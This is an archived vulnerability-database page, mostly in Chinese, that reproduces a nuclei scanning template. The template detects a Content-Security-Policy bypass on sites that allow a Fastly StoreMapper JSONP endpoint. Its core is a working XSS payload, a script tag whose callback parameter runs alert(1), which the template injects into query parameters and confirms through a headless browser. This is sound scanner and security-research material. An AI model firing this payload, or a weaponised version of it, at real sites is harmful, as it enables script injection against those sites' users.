---
title: 'fastly-storemapper-csp-bypass: Content-Security-Policy Bypass - Fastly StoreMapper'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Fastly StoreMapper
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/fastly-storemapper-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/gVyHH8zC3s-cdZKLnybrY0o2NOk-qgeHCoUk2Ved7LuGvcroMb98DaBkK0rDZZQXvic-0NJSA1mXYAZDfrqd-kr3GvOl_PG5xs7hsQVNVKAZ0I09DKG8NK5V2YwOsms
references:
- https://s4e.io/tools/fastly-storemapper-content-security-policy-bypass-scanner
- https://docs.fastly.com/products/fastly-client-side-protection
- https://www.fastly.com/documentation/guides/security/client-side-protection/about-client-side-protection/
- https://experienceleague.adobe.com/en/docs/commerce-on-cloud/user-guide/cdn/custom-vcl-snippets/fastly-vcl-bypass-to-origin
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
---

# fastly-storemapper-csp-bypass: Content-Security-Policy Bypass - Fastly StoreMapper

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gVyHH8zC3s-cdZKLnybrY0o2NOk-qgeHCoUk2Ved7LuGvcroMb98DaBkK0rDZZQXvic-0NJSA1mXYAZDfrqd-kr3GvOl_PG5xs7hsQVNVKAZ0I09DKG8NK5V2YwOsms) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Fastly StoreMapper
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: fastly-storemapper-csp-bypass

info:
  name: Content-Security-Policy Bypass - Fastly StoreMapper
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,fastly-storemapper,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "fastly.net"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: fastly_storemapper_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://storemapper-herokuapp-com.global.ssl.fastly.net/api/users/9223/stores.js?callback=alert(1)-"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "fastly_storemapper_csp_xss == true"
# digest: 490a0046304402201f764aa73a839422580ff0a11e2ab521ac540ed306a9f63748e69b7ffbd8562402200bdd2eabaaf55282667c404c78e8c77262c4cef7cd4b0f76ed10684f170d7808:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fastly-storemapper-csp-bypass-content-security-policy-bypass-fastly-storemapper.yaml`](../../pocs/2025/2025_fastly-storemapper-csp-bypass-content-security-policy-bypass-fastly-storemapper.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/fastly-storemapper-csp-bypass.yaml
- https://s4e.io/tools/fastly-storemapper-content-security-policy-bypass-scanner
- https://docs.fastly.com/products/fastly-client-side-protection
- https://www.fastly.com/documentation/guides/security/client-side-protection/about-client-side-protection/
- https://experienceleague.adobe.com/en/docs/commerce-on-cloud/user-guide/cdn/custom-vcl-snippets/fastly-vcl-bypass-to-origin
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
